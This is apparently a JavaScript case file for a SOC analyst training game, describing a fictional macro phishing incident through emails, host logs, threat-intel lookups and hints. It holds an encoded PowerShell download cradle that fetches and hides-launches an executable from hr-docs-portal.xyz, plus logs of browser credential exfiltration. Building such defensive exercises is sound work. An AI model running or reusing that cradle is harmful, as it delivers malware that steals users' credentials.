/* ==========================================================================
   SENTINEL OS // Case 03 Dataset (INC-2026-03)
   "Malicious Invoice Macro & InfoStealer Dropper" (Easy)
   30 Logs on 1 Host (HR-WKSTN-11), Straightforward Linear Chain:
   Spoofed .xlsm Email -> EXCEL.EXE -> cmd.exe -> Base64 PowerShell ->
   hr-docs-portal.xyz (91.134.208.67) -> C:\Users\Public\hr_sync_agent.exe
   ========================================================================== */

(function (global) {
  'use strict';

  const CTIOS = global.CTIOS;
  if (!CTIOS || typeof CTIOS.registerCase !== 'function') return;

  const XLSM_SHA256 =
    '4c8d1f92a3b7e054c6129f8a3d7e5b012a4f8c9e6d3b1a705e9c2f4a8b6d1e30';
  const DROPPER_SHA256 =
    'a7f3e2109c4d8b56e1204f9a8c3d7b25e6019a4c8b2d7f3e5a10c9b4d8e2f615';

  // Exact UTF-16LE Base64 PowerShell -EncodedCommand.
  // Decodes via Terminal `base64 -d` or Decoder `From Base64` to:
  // $u='https://hr-docs-portal.xyz/assets/hr_sync_agent.exe';$o='C:\Users\Public\hr_sync_agent.exe';Invoke-WebRequest -Uri $u -OutFile $o;Start-Process $o -WindowStyle Hidden
  const PS_B64_CMD =
    'JAB1AD0AJwBoAHQAdABwAHMAOgAvAC8AaAByAC0AZABvAGMAcwAtAHAAbwByAHQAYQBsAC4AeAB5AHoALwBhAHMAcwBlAHQAcwAvAGgAcgBfAHMAeQBuAGMAXwBhAGcAZQBuAHQALgBlAHgAZQAnADsAJABvAD0AJwBDADoAXABVAHMAZQByAHMAXABQAHUAYgBsAGkAYwBcAGgAcgBfAHMAeQBuAGMAXwBhAGcAZQBuAHQALgBlAHgAZQAnADsASQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0ACAALQBVAHIAaQAgACQAdQAgAC0ATwB1AHQARgBpAGwAZQAgACQAbwA7AFMAdABhAHIAdAAtAFAAcgBvAGMAZQBzAHMAIAAkAG8AIAAtAFcAaQBuAGQAbwB3AFMAdAB5AGwAZQAgAEgAaQBkAGQAZQBuAA==';

  const case03 = {
    caseId: 'INC-2026-03',
    title: 'Malicious Invoice Macro & InfoStealer Dropper',
    shortLabel: 'INC-2026-03 — Invoice Macro & Dropper (Easy)',
    difficulty: 'Easy',
    affectedAsset: 'HR-WKSTN-11',

    emails: [
      {
        id: 'c8-mail-001',
        fromName: 'SOC Tier-1 Triage',
        fromEmail: 'soc-t1@meridian-logistics.eu',
        to: 'cti-desk@meridian-logistics.eu',
        date: '2026-11-30 11:25',
        dateHeader: 'Mon, 30 Nov 2026 11:25:00 +0000',
        subject: '[ESCALATION] Excel Spawned Encoded PowerShell on HR-WKSTN-11',
        snippet: 'EDR flagged EXCEL.EXE spawning cmd.exe -> powershell.exe -EncodedCommand shortly after opening Q4_Payroll_Adjustment_2026.xlsm...',
        escalated: true,
        attachments: [],
        body:
          'CTI Desk,\n\n' +
          'Endpoint Detection & Response (EDR) alerted on HR workstation HR-WKSTN-11 (10.42.16.41, user MERIDIAN\\l.novakova) after a macro-enabled Excel workbook spawned an encoded PowerShell process.\n\n' +
          'Please trace the full execution chain:\n' +
          '  1. Verify the malicious .xlsm attachment SHA-256 hash in VirusTotal & Malware Sandbox.\n' +
          '  2. Decode the PowerShell -EncodedCommand in Terminal (base64 -d) or Decoder.\n' +
          '  3. Identify the payload download URL, C2 IP address, and dropped executable path.\n\n' +
          '— SOC Tier-1 Triage',
        rawSource:
          'From: SOC Tier-1 Triage <soc-t1@meridian-logistics.eu>\n' +
          'To: cti-desk@meridian-logistics.eu\n' +
          'Date: Mon, 30 Nov 2026 11:25:00 +0000\n' +
          'Subject: [ESCALATION] Excel Spawned Encoded PowerShell on HR-WKSTN-11\n' +
          'X-Meridian-Ticket: INC-2026-03'
      },
      {
        id: 'c8-mail-002',
        fromName: 'EU Payroll Benefits Desk',
        fromEmail: 'payroll-notices@eu-benefits-desk.com',
        to: 'l.novakova@meridian-logistics.eu',
        date: '2026-11-30 11:04',
        dateHeader: 'Mon, 30 Nov 2026 11:04:18 +0000',
        subject: 'URGENT: Q4 Payroll Adjustment Schedule — Enable Content to View',
        snippet: 'Please open the attached macro workbook Q4_Payroll_Adjustment_2026.xlsm and click Enable Content...',
        escalated: false,
        attachments: [
          {
            name: 'Q4_Payroll_Adjustment_2026.xlsm',
            size: '146 KB',
            sha256: XLSM_SHA256
          }
        ],
        body:
          'Hello Lucie,\n\n' +
          'Attached is the updated Q4 employee benefits & payroll adjustment invoice schedule. Due to EU formatting macros, please click "Enable Editing" and "Enable Content" in Microsoft Excel to populate the figures.\n\n' +
          'Kind regards,\nEU Payroll Benefits Desk',
        rawSource:
          'Return-Path: <mailer@hr-docs-portal.xyz>\n' +
          'Received: from hr-docs-portal.xyz (91.134.208.67) by mail-gw.meridian-logistics.eu\n' +
          'Authentication-Results: spf=fail smtp.mailfrom=eu-benefits-desk.com; dkim=none; dmarc=fail\n' +
          'From: EU Payroll Benefits Desk <payroll-notices@eu-benefits-desk.com>\n' +
          'To: l.novakova@meridian-logistics.eu\n' +
          'Date: Mon, 30 Nov 2026 11:04:18 +0000\n' +
          'Subject: URGENT: Q4 Payroll Adjustment Schedule — Enable Content to View'
      },
      {
        id: 'c8-mail-003',
        fromName: 'Meridian IT Helpdesk',
        fromEmail: 'helpdesk@meridian-logistics.eu',
        to: 'all-staff@meridian-logistics.eu',
        date: '2026-11-30 09:00',
        dateHeader: 'Mon, 30 Nov 2026 09:00:00 +0000',
        subject: 'Reminder: Scheduled Chrome & Office Updates Today',
        snippet: 'Routine signed GoogleUpdate.exe and OfficeClickToRun.exe background checks will run on workstations...',
        escalated: false,
        attachments: [],
        body:
          'Hi everyone,\n\n' +
          'Just a quick reminder that signed GoogleUpdate.exe and OfficeClickToRun.exe maintenance checks are running across HR and Finance workstations today.\n\n' +
          '— IT Helpdesk',
        rawSource:
          'From: Meridian IT Helpdesk <helpdesk@meridian-logistics.eu>\n' +
          'To: all-staff@meridian-logistics.eu\n' +
          'Date: Mon, 30 Nov 2026 09:00:00 +0000\n' +
          'Subject: Reminder: Scheduled Chrome & Office Updates Today'
      }
    ],

    logs: [
      {
        id: 'EVT-8001',
        timestamp: '2026-11-30 10:40:02.110',
        host: 'HR-WKSTN-11',
        eventType: 'Process',
        source: 'OUTLOOK.EXE',
        details: 'User MERIDIAN\\l.novakova started Microsoft Outlook (signed)',
        payload: { win_event_id: 4688, user: 'MERIDIAN\\l.novakova', host_ip: '10.42.16.41', process_name: 'OUTLOOK.EXE' }
      },
      {
        id: 'EVT-8002',
        timestamp: '2026-11-30 10:42:18.304',
        host: 'HR-WKSTN-11',
        eventType: 'DNS',
        source: 'svchost.exe',
        details: 'Query A outlook.office365.com -> 52.96.165.130',
        payload: { src_ip: '10.42.16.41', query: 'outlook.office365.com', answer: '52.96.165.130' }
      },
      {
        id: 'EVT-8003',
        timestamp: '2026-11-30 10:45:11.812',
        host: 'HR-WKSTN-11',
        eventType: 'Process',
        source: 'GoogleUpdate.exe',
        details: 'Signed background update check completed cleanly (Chrome 131.0)',
        payload: { win_event_id: 4688, user: 'NT AUTHORITY\\SYSTEM', process_name: 'GoogleUpdate.exe', signed: true }
      },
      {
        id: 'EVT-8004',
        timestamp: '2026-11-30 10:48:33.509',
        host: 'HR-WKSTN-11',
        eventType: 'Network',
        source: 'chrome.exe',
        details: 'TCP 10.42.16.41:49810 -> 104.18.26.120:443 (HTTPS GET HR portal intranet assets, 34.2 KB)',
        payload: { src_ip: '10.42.16.41', dest_ip: '104.18.26.120', bytes_out: 35020 }
      },
      {
        id: 'EVT-8005',
        timestamp: '2026-11-30 10:52:09.118',
        host: 'HR-WKSTN-11',
        eventType: 'Process',
        source: 'OfficeClickToRun.exe',
        details: 'Signed Microsoft 365 Apps background health check completed',
        payload: { win_event_id: 4688, user: 'NT AUTHORITY\\SYSTEM', process_name: 'OfficeClickToRun.exe', signed: true }
      },
      {
        id: 'EVT-8006',
        timestamp: '2026-11-30 10:56:44.002',
        host: 'HR-WKSTN-11',
        eventType: 'DNS',
        source: 'svchost.exe',
        details: 'Query A hr-portal.meridian-logistics.eu -> 10.42.10.24',
        payload: { src_ip: '10.42.16.41', query: 'hr-portal.meridian-logistics.eu', answer: '10.42.10.24' }
      },
      {
        id: 'EVT-8007',
        timestamp: '2026-11-30 11:01:22.410',
        host: 'HR-WKSTN-11',
        eventType: 'Process',
        source: 'MsMpEng.exe',
        details: 'Windows Defender definition update check completed (0 threats)',
        payload: { win_event_id: 4688, user: 'NT AUTHORITY\\SYSTEM', process_name: 'MsMpEng.exe' }
      },
      {
        id: 'EVT-8008',
        timestamp: '2026-11-30 11:04:20.119',
        host: 'HR-WKSTN-11',
        eventType: 'Network',
        source: 'OUTLOOK.EXE',
        details: 'TCP 10.42.16.41:50142 -> 52.96.165.130:443 (Downloaded new email attachment Q4_Payroll_Adjustment_2026.xlsm, 146 KB)',
        payload: { src_ip: '10.42.16.41', dest_ip: '52.96.165.130', attachment: 'Q4_Payroll_Adjustment_2026.xlsm' }
      },
      {
        id: 'EVT-8009',
        timestamp: '2026-11-30 11:06:14.770',
        host: 'HR-WKSTN-11',
        eventType: 'Process',
        source: 'EXCEL.EXE',
        details: 'User MERIDIAN\\l.novakova opened attachment C:\\Users\\l.novakova\\AppData\\Local\\Temp\\Q4_Payroll_Adjustment_2026.xlsm (SHA-256: ' + XLSM_SHA256 + ')',
        payload: {
          win_event_id: 4688,
          host_ip: '10.42.16.41',
          user: 'MERIDIAN\\l.novakova',
          process_name: 'EXCEL.EXE',
          parent_process: 'OUTLOOK.EXE',
          file_opened: 'Q4_Payroll_Adjustment_2026.xlsm',
          sha256: XLSM_SHA256
        }
      },
      {
        id: 'EVT-8010',
        timestamp: '2026-11-30 11:06:29.104',
        host: 'HR-WKSTN-11',
        eventType: 'Process',
        source: 'EXCEL.EXE',
        details: 'VBA Macro Execution: AutoOpen() enabled by user inside Q4_Payroll_Adjustment_2026.xlsm',
        payload: { win_event_id: 4688, user: 'MERIDIAN\\l.novakova', process_name: 'EXCEL.EXE', macro: 'AutoOpen', sha256: XLSM_SHA256 }
      },
      {
        id: 'EVT-8011',
        timestamp: '2026-11-30 11:06:31.218',
        host: 'HR-WKSTN-11',
        eventType: 'Process',
        source: 'cmd.exe',
        details: 'ALERT Suspicious Child Process: EXCEL.EXE spawned cmd.exe /c powershell.exe -NoP -W Hidden -EncodedCommand ' + PS_B64_CMD,
        payload: {
          win_event_id: 4688,
          host_ip: '10.42.16.41',
          user: 'MERIDIAN\\l.novakova',
          parent_process: 'EXCEL.EXE',
          process_name: 'cmd.exe',
          command_line: 'cmd.exe /c powershell.exe -NoP -W Hidden -EncodedCommand ' + PS_B64_CMD
        }
      },
      {
        id: 'EVT-8012',
        timestamp: '2026-11-30 11:06:31.690',
        host: 'HR-WKSTN-11',
        eventType: 'Process',
        source: 'powershell.exe',
        details: 'EID 4688 Parent: cmd.exe -> powershell.exe -NoP -W Hidden -EncodedCommand ' + PS_B64_CMD,
        payload: {
          win_event_id: 4688,
          host_ip: '10.42.16.41',
          user: 'MERIDIAN\\l.novakova',
          parent_process: 'cmd.exe',
          process_name: 'powershell.exe',
          command_line: 'powershell.exe -NoP -W Hidden -EncodedCommand ' + PS_B64_CMD
        }
      },
      {
        id: 'EVT-8013',
        timestamp: '2026-11-30 11:06:33.044',
        host: 'HR-WKSTN-11',
        eventType: 'DNS',
        source: 'powershell.exe',
        details: 'Query A hr-docs-portal.xyz -> 91.134.208.67',
        payload: { src_ip: '10.42.16.41', process_name: 'powershell.exe', query: 'hr-docs-portal.xyz', answer: '91.134.208.67' }
      },
      {
        id: 'EVT-8014',
        timestamp: '2026-11-30 11:06:34.219',
        host: 'HR-WKSTN-11',
        eventType: 'Network',
        source: 'powershell.exe',
        details: 'TCP 10.42.16.41:50984 -> 91.134.208.67:443 (HTTPS GET https://hr-docs-portal.xyz/assets/hr_sync_agent.exe, 284 KB downloaded)',
        payload: {
          src_ip: '10.42.16.41',
          dest_ip: '91.134.208.67',
          dest_domain: 'hr-docs-portal.xyz',
          url: 'https://hr-docs-portal.xyz/assets/hr_sync_agent.exe',
          bytes_in: 290816
        }
      },
      {
        id: 'EVT-8015',
        timestamp: '2026-11-30 11:06:35.802',
        host: 'HR-WKSTN-11',
        eventType: 'Process',
        source: 'hr_sync_agent.exe',
        details: 'EID 4688 Dropped executable launched: C:\\Users\\Public\\hr_sync_agent.exe (SHA-256: ' + DROPPER_SHA256 + ', unsigned)',
        payload: {
          win_event_id: 4688,
          host_ip: '10.42.16.41',
          user: 'MERIDIAN\\l.novakova',
          parent_process: 'powershell.exe',
          process_name: 'hr_sync_agent.exe',
          image: 'C:\\Users\\Public\\hr_sync_agent.exe',
          sha256: DROPPER_SHA256,
          signed: false
        }
      },
      {
        id: 'EVT-8016',
        timestamp: '2026-11-30 11:06:39.441',
        host: 'HR-WKSTN-11',
        eventType: 'Process',
        source: 'hr_sync_agent.exe',
        details: 'Credential Access Alert: C:\\Users\\Public\\hr_sync_agent.exe read Chrome Login Data & Cookies database',
        payload: { user: 'MERIDIAN\\l.novakova', process_name: 'hr_sync_agent.exe', target_path: 'C:\\Users\\l.novakova\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data' }
      },
      {
        id: 'EVT-8017',
        timestamp: '2026-11-30 11:06:42.905',
        host: 'HR-WKSTN-11',
        eventType: 'Network',
        source: 'hr_sync_agent.exe',
        details: 'TCP 10.42.16.41:51018 -> 91.134.208.67:443 (HTTPS POST /api/checkin on hr-docs-portal.xyz, exfiltrated 48.6 KB)',
        payload: { src_ip: '10.42.16.41', dest_ip: '91.134.208.67', dest_domain: 'hr-docs-portal.xyz', url: 'https://hr-docs-portal.xyz/api/checkin', bytes_out: 49766 }
      },
      {
        id: 'EVT-8018',
        timestamp: '2026-11-30 11:08:11.209',
        host: 'HR-WKSTN-11',
        eventType: 'DNS',
        source: 'chrome.exe',
        details: 'Query A fonts.googleapis.com -> 142.250.185.106',
        payload: { src_ip: '10.42.16.41', query: 'fonts.googleapis.com', answer: '142.250.185.106' }
      },
      {
        id: 'EVT-8019',
        timestamp: '2026-11-30 11:09:45.004',
        host: 'HR-WKSTN-11',
        eventType: 'Network',
        source: 'OUTLOOK.EXE',
        details: 'TCP 10.42.16.41:51202 -> 52.96.165.130:443 (HTTPS mailbox sync, 9.1 KB)',
        payload: { src_ip: '10.42.16.41', dest_ip: '52.96.165.130', bytes_out: 9318 }
      },
      {
        id: 'EVT-8020',
        timestamp: '2026-11-30 11:11:02.612',
        host: 'HR-WKSTN-11',
        eventType: 'Process',
        source: 'svchost.exe',
        details: 'Windows Time service NTP synchronization succeeded',
        payload: { win_event_id: 4688, user: 'NT AUTHORITY\\LOCAL SERVICE', process_name: 'svchost.exe' }
      },
      {
        id: 'EVT-8021',
        timestamp: '2026-11-30 11:12:40.319',
        host: 'HR-WKSTN-11',
        eventType: 'Network',
        source: 'hr_sync_agent.exe',
        details: 'TCP 10.42.16.41:51390 -> 91.134.208.67:443 (HTTPS C2 heartbeat POST /api/checkin, 4.2 KB)',
        payload: { src_ip: '10.42.16.41', dest_ip: '91.134.208.67', dest_domain: 'hr-docs-portal.xyz', bytes_out: 4300 }
      },
      {
        id: 'EVT-8022',
        timestamp: '2026-11-30 11:14:18.005',
        host: 'HR-WKSTN-11',
        eventType: 'DNS',
        source: 'svchost.exe',
        details: 'Query A settings-win.data.microsoft.com -> 52.96.165.130',
        payload: { src_ip: '10.42.16.41', query: 'settings-win.data.microsoft.com', answer: '52.96.165.130' }
      },
      {
        id: 'EVT-8023',
        timestamp: '2026-11-30 11:15:50.882',
        host: 'HR-WKSTN-11',
        eventType: 'Process',
        source: 'WINWORD.EXE',
        details: 'User MERIDIAN\\l.novakova opened local document C:\\Users\\l.novakova\\Documents\\Onboarding_Checklist.docx',
        payload: { win_event_id: 4688, user: 'MERIDIAN\\l.novakova', process_name: 'WINWORD.EXE' }
      },
      {
        id: 'EVT-8024',
        timestamp: '2026-11-30 11:17:12.114',
        host: 'HR-WKSTN-11',
        eventType: 'Network',
        source: 'chrome.exe',
        details: 'TCP 10.42.16.41:51580 -> 104.18.26.120:443 (HTTPS GET HR knowledge base, 19.4 KB)',
        payload: { src_ip: '10.42.16.41', dest_ip: '104.18.26.120', bytes_out: 19865 }
      },
      {
        id: 'EVT-8025',
        timestamp: '2026-11-30 11:18:41.503',
        host: 'HR-WKSTN-11',
        eventType: 'Network',
        source: 'hr_sync_agent.exe',
        details: 'TCP 10.42.16.41:51644 -> 91.134.208.67:443 (HTTPS C2 heartbeat POST /api/checkin, 4.1 KB)',
        payload: { src_ip: '10.42.16.41', dest_ip: '91.134.208.67', dest_domain: 'hr-docs-portal.xyz', bytes_out: 4198 }
      },
      {
        id: 'EVT-8026',
        timestamp: '2026-11-30 11:20:05.771',
        host: 'HR-WKSTN-11',
        eventType: 'Process',
        source: 'SearchIndexer.exe',
        details: 'Routine Windows Search background indexing pass completed',
        payload: { win_event_id: 4688, user: 'NT AUTHORITY\\SYSTEM', process_name: 'SearchIndexer.exe' }
      },
      {
        id: 'EVT-8027',
        timestamp: '2026-11-30 11:21:33.220',
        host: 'HR-WKSTN-11',
        eventType: 'DNS',
        source: 'svchost.exe',
        details: 'Query A teams.microsoft.com -> 52.96.165.130',
        payload: { src_ip: '10.42.16.41', query: 'teams.microsoft.com', answer: '52.96.165.130' }
      },
      {
        id: 'EVT-8028',
        timestamp: '2026-11-30 11:22:48.910',
        host: 'HR-WKSTN-11',
        eventType: 'Network',
        source: 'OUTLOOK.EXE',
        details: 'TCP 10.42.16.41:51812 -> 52.96.165.130:443 (HTTPS routine Exchange sync, 8.4 KB)',
        payload: { src_ip: '10.42.16.41', dest_ip: '52.96.165.130', bytes_out: 8601 }
      },
      {
        id: 'EVT-8029',
        timestamp: '2026-11-30 11:24:09.105',
        host: 'HR-WKSTN-11',
        eventType: 'Network',
        source: 'hr_sync_agent.exe',
        details: 'TCP 10.42.16.41:51904 -> 91.134.208.67:443 (HTTPS C2 heartbeat POST /api/checkin, 4.2 KB)',
        payload: { src_ip: '10.42.16.41', dest_ip: '91.134.208.67', dest_domain: 'hr-docs-portal.xyz', bytes_out: 4300 }
      },
      {
        id: 'EVT-8030',
        timestamp: '2026-11-30 11:24:55.412',
        host: 'HR-WKSTN-11',
        eventType: 'Process',
        source: 'EDR-Agent',
        details: 'P2 Alert Escalated: Office macro spawned encoded PowerShell & unsigned dropper C:\\Users\\Public\\hr_sync_agent.exe on HR-WKSTN-11',
        payload: { host_ip: '10.42.16.41', alert_id: 'INC-2026-03', dropped_file: 'C:\\Users\\Public\\hr_sync_agent.exe' }
      }
    ],

    osint: {
      hq: { label: 'Meridian HQ (Frankfurt, DE)', lat: 50.1109, lon: 8.6821 },

      virustotal: {
        [XLSM_SHA256]: {
          indicator: XLSM_SHA256,
          type: 'File (MS Excel Macro .xlsm)',
          label: 'TrojanDownloader.VBA.InvoiceMacro',
          verdict: 'malicious',
          detections: 51,
          totalEngines: 72,
          tags: ['vba-macro', 'autoopen', 'powershell-cradle', 'phishing-attachment'],
          metadata: {
            'File Name': 'Q4_Payroll_Adjustment_2026.xlsm',
            'File Size': '146 KB',
            'First Seen': '2026-11-30 10:15 UTC',
            'Macro Trigger': 'AutoOpen() -> cmd.exe -> powershell.exe -EncodedCommand'
          },
          vendors: [
            { engine: 'Microsoft Defender', result: 'TrojanDownloader:O97M/Donoff.YA!MTB' },
            { engine: 'CrowdStrike Falcon', result: 'Malicious.VBA.PowerShellDropper' },
            { engine: 'ESET-NOD32', result: 'VBA/TrojanDownloader.Agent.ZPQ' }
          ]
        },
        [DROPPER_SHA256]: {
          indicator: DROPPER_SHA256,
          type: 'File (PE32 Executable)',
          label: 'InfoStealer.LummaLite.Dropper',
          verdict: 'malicious',
          detections: 58,
          totalEngines: 72,
          tags: ['infostealer', 'browser-creds', 'unsigned-pe'],
          metadata: {
            'File Name': 'hr_sync_agent.exe',
            'Dropped Path': 'C:\\Users\\Public\\hr_sync_agent.exe',
            'C2 Endpoint': 'https://hr-docs-portal.xyz/api/checkin (91.134.208.67)'
          },
          vendors: [
            { engine: 'Microsoft Defender', result: 'TrojanSpy:Win32/LummaStealer!MTB' },
            { engine: 'SentinelOne', result: 'Static AI — Malicious InfoStealer' }
          ]
        },
        'hr-docs-portal.xyz': {
          indicator: 'hr-docs-portal.xyz',
          type: 'Domain',
          label: 'InfoStealer Payload Staging & C2 Domain',
          verdict: 'malicious',
          detections: 27,
          totalEngines: 92,
          tags: ['malware-staging', 'infostealer-c2', 'newly-registered'],
          metadata: {
            'Resolved IP': '91.134.208.67',
            'Registered': '2026-11-28 UTC (2 days ago)',
            'Hosted Payload': '/assets/hr_sync_agent.exe'
          },
          vendors: [
            { engine: 'URLhaus', result: 'Active Malware Distribution (.exe)' },
            { engine: 'Proofpoint ET', result: 'ET MALWARE InfoStealer Check-in Domain' }
          ]
        },
        '91.134.208.67': {
          indicator: '91.134.208.67',
          type: 'IPv4 Address',
          label: 'InfoStealer Dropper & C2 Server (OVH VPS)',
          verdict: 'malicious',
          detections: 30,
          totalEngines: 92,
          tags: ['c2-server', 'payload-host', 'ovh-vps'],
          metadata: {
            'ASN / Org': 'AS16276 OVH SAS (Strasbourg, FR)',
            'Domain': 'hr-docs-portal.xyz',
            'Activity': 'Serves /assets/hr_sync_agent.exe & collects POST /api/checkin'
          },
          vendors: [
            { engine: 'ThreatFox', result: 'LummaLite InfoStealer C2' },
            { engine: 'AlienVault OTX', result: 'Malicious Dropper Host' }
          ]
        },
        '52.96.165.130': {
          indicator: '52.96.165.130',
          type: 'IPv4 Address',
          label: 'Microsoft 365 Exchange Online',
          verdict: 'clean',
          detections: 0,
          totalEngines: 92,
          tags: ['microsoft', 'benign'],
          metadata: { 'ASN / Org': 'AS8075 Microsoft Corporation' },
          vendors: []
        }
      },

      whois: {
        'hr-docs-portal.xyz': {
          query: 'hr-docs-portal.xyz',
          objectType: 'Domain',
          registrar: 'Porkbun LLC',
          created: '2026-11-28 06:40:12 UTC (2 days ago)',
          updated: '2026-11-28 06:45:00 UTC',
          expires: '2027-11-28 06:40:12 UTC',
          registrantOrg: 'Private by Design, LLC',
          registrantCountry: 'US',
          status: ['clientTransferProhibited'],
          nameServers: ['curitiba.ns.porkbun.com', 'fortaleza.ns.porkbun.com'],
          abuseEmail: 'abuse@porkbun.com'
        },
        '91.134.208.67': {
          query: '91.134.208.67',
          objectType: 'IPv4 Netblock',
          registrar: 'RIPE NCC',
          created: '2021-07-05 UTC',
          updated: '2026-11-28 UTC',
          expires: 'N/A (Allocated Netblock)',
          registrantOrg: 'OVH SAS — VPS Hosting',
          registrantCountry: 'FR',
          asn: 'AS16276',
          cidr: '91.134.208.0/24',
          status: ['ASSIGNED PA'],
          nameServers: ['dns10.ovh.net'],
          abuseEmail: 'abuse@ovh.net'
        }
      },

      shodanAliases: {
        'hr-docs-portal.xyz': '91.134.208.67'
      },

      shodan: {
        '91.134.208.67': {
          ip: '91.134.208.67',
          hostnames: ['hr-docs-portal.xyz'],
          org: 'OVH SAS',
          isp: 'OVHcloud Public VPS',
          asn: 'AS16276',
          country: 'France (Strasbourg)',
          lastSeen: '2026-11-30 10:55 UTC',
          services: [
            {
              port: 443,
              proto: 'TCP/HTTPS',
              product: 'nginx/1.24.0',
              banner: 'HTTP/1.1 200 OK\nServer: nginx/1.24.0\nContent-Type: application/octet-stream\nTLS-CN: hr-docs-portal.xyz'
            },
            {
              port: 25,
              proto: 'TCP/SMTP',
              product: 'Postfix smtpd',
              banner: '220 hr-docs-portal.xyz ESMTP Postfix'
            }
          ]
        }
      },

      geoip: {
        '91.134.208.67': {
          ip: '91.134.208.67',
          city: 'Strasbourg',
          country: 'France',
          lat: 48.5734,
          lon: 7.7521,
          asn: 'AS16276',
          org: 'OVH SAS (VPS)',
          verdict: 'malicious',
          context: 'Hosts hr-docs-portal.xyz payload dropper (/assets/hr_sync_agent.exe) and InfoStealer C2 (/api/checkin).'
        },
        '52.96.165.130': {
          ip: '52.96.165.130',
          city: 'London',
          country: 'United Kingdom',
          lat: 51.5074,
          lon: -0.1278,
          asn: 'AS8075',
          org: 'Microsoft Corporation',
          verdict: 'clean',
          context: 'Benign Microsoft 365 Exchange Online traffic.'
        },
        '104.18.26.120': {
          ip: '104.18.26.120',
          city: 'Amsterdam',
          country: 'Netherlands',
          lat: 52.3676,
          lon: 4.9041,
          asn: 'AS13335',
          org: 'Cloudflare Inc.',
          verdict: 'clean',
          context: 'Benign corporate intranet CDN edge.'
        }
      },

      codePaste: [],
      threatForum: [],

      sandbox: {
        [XLSM_SHA256]: {
          filename: 'Q4_Payroll_Adjustment_2026.xlsm',
          sha256: XLSM_SHA256,
          fileType: 'Microsoft Excel OpenXML Macro Workbook (.xlsm)',
          size: '146 KB',
          verdict: 'malicious',
          score: 94,
          threatLabel: 'VBA Macro Downloader -> PowerShell Dropper',
          environment: 'Windows 11 x64 + Office 365 (Detonated 120s)',
          processTree: [
            { depth: 0, name: 'EXCEL.EXE', pid: '3104', cmdline: 'EXCEL.EXE "Q4_Payroll_Adjustment_2026.xlsm"' },
            { depth: 1, name: 'cmd.exe', pid: '3488', cmdline: 'cmd.exe /c powershell.exe -NoP -W Hidden -EncodedCommand ' + PS_B64_CMD },
            { depth: 2, name: 'powershell.exe', pid: '3520', cmdline: 'Invoke-WebRequest -Uri https://hr-docs-portal.xyz/assets/hr_sync_agent.exe -OutFile C:\\Users\\Public\\hr_sync_agent.exe' },
            { depth: 3, name: 'hr_sync_agent.exe', pid: '3692', cmdline: 'C:\\Users\\Public\\hr_sync_agent.exe' }
          ],
          networkActivity: [
            { type: 'DNS', dest: 'hr-docs-portal.xyz -> 91.134.208.67', details: 'A record resolution from powershell.exe' },
            { type: 'HTTPS Download', dest: 'https://hr-docs-portal.xyz/assets/hr_sync_agent.exe', details: '284 KB PE32 payload downloaded to C:\\Users\\Public\\hr_sync_agent.exe' },
            { type: 'HTTPS C2', dest: 'https://hr-docs-portal.xyz/api/checkin (91.134.208.67:443)', details: 'Exfiltrates Chrome Login Data & session cookies' }
          ],
          persistence: [
            { kind: 'Dropped File', path: 'C:\\Users\\Public\\hr_sync_agent.exe', value: 'SHA-256: ' + DROPPER_SHA256 }
          ],
          strings: [
            'Sub AutoOpen()',
            'Shell "cmd.exe /c powershell.exe -NoP -W Hidden -EncodedCommand ..."',
            'https://hr-docs-portal.xyz/assets/hr_sync_agent.exe',
            'C:\\Users\\Public\\hr_sync_agent.exe'
          ]
        },
        [DROPPER_SHA256]: {
          filename: 'hr_sync_agent.exe',
          sha256: DROPPER_SHA256,
          fileType: 'PE32 Executable (Unsigned)',
          size: '284 KB',
          verdict: 'malicious',
          score: 97,
          threatLabel: 'LummaLite InfoStealer',
          environment: 'Windows 11 x64 (Detonated 120s)',
          processTree: [
            { depth: 0, name: 'hr_sync_agent.exe', pid: '3692', cmdline: 'C:\\Users\\Public\\hr_sync_agent.exe' }
          ],
          networkActivity: [
            { type: 'HTTPS C2', dest: '91.134.208.67:443 (hr-docs-portal.xyz)', details: 'POST /api/checkin — browser credential archive' }
          ],
          persistence: [
            { kind: 'File Drop', path: 'C:\\Users\\Public\\hr_sync_agent.exe', value: 'Launched via Start-Process -WindowStyle Hidden' }
          ],
          strings: [
            'https://hr-docs-portal.xyz/api/checkin',
            '\\Google\\Chrome\\User Data\\Default\\Login Data',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) HrSync/1.0'
          ]
        }
      },

      strings: {
        'hr_sync_agent.exe': {
          name: 'hr_sync_agent.exe (C:\\Users\\Public\\hr_sync_agent.exe)',
          lines: [
            'https://hr-docs-portal.xyz/api/checkin',
            '91.134.208.67',
            '\\Google\\Chrome\\User Data\\Default\\Login Data',
            '\\Microsoft\\Edge\\User Data\\Default\\Login Data',
            'Content-Type: multipart/form-data'
          ]
        }
      },

      httpHeaders: {
        'https://hr-docs-portal.xyz/assets/hr_sync_agent.exe': [
          'HTTP/1.1 200 OK',
          'Server: nginx/1.24.0',
          'Content-Type: application/octet-stream',
          'Content-Length: 290816',
          'Content-Disposition: attachment; filename="hr_sync_agent.exe"'
        ],
        'hr-docs-portal.xyz': [
          'HTTP/1.1 200 OK',
          'Server: nginx/1.24.0',
          'Content-Type: application/octet-stream'
        ]
      },

      dns: {
        'hr-docs-portal.xyz': {
          A: ['hr-docs-portal.xyz. 300 IN A 91.134.208.67']
        }
      }
    },

    teamchat: {
      triageChannelName: 'inc-2026-03-triage',
      triageTopic: 'Excel Macro & InfoStealer Dropper · HR-WKSTN-11',
      triageMessages: [
        {
          author: 'SOC Tier-1 Triage',
          initials: 'T1',
          role: 'SOC Alert',
          kind: 'bot',
          time: '11:25',
          body:
            'New Easy Case Assigned (INC-2026-03): HR-WKSTN-11 opened a spoofed payroll .xlsm attachment that spawned an encoded PowerShell download cradle. Reconstruct the chain and submit your IOC briefing.'
        }
      ],
      dmMessages: [
        {
          author: 'Marek Novák',
          initials: 'MN',
          role: 'Lead CTI Analyst',
          kind: 'mentor',
          time: '11:26',
          body:
            'Nice linear malware-dropper triage for you here. Grab the .xlsm SHA-256 from Mail Client and check it in VirusTotal / Malware Sandbox, then decode the Base64 PowerShell command from LogViewer using Terminal (`base64 -d`) or Decoder (`From Base64`). Let me know if you want a hint.'
        }
      ],
      hints: [
        {
          id: 'h8-1',
          question: 'Where do I get the malicious attachment SHA-256?',
          reply:
            'Open Mail Client and select the "EU Payroll Benefits Desk" email. You can copy the SHA-256 directly from the attachment card (or click it to pivot into VirusTotal and Malware Sandbox).'
        },
        {
          id: 'h8-2',
          question: 'How do I decode the PowerShell -EncodedCommand?',
          reply:
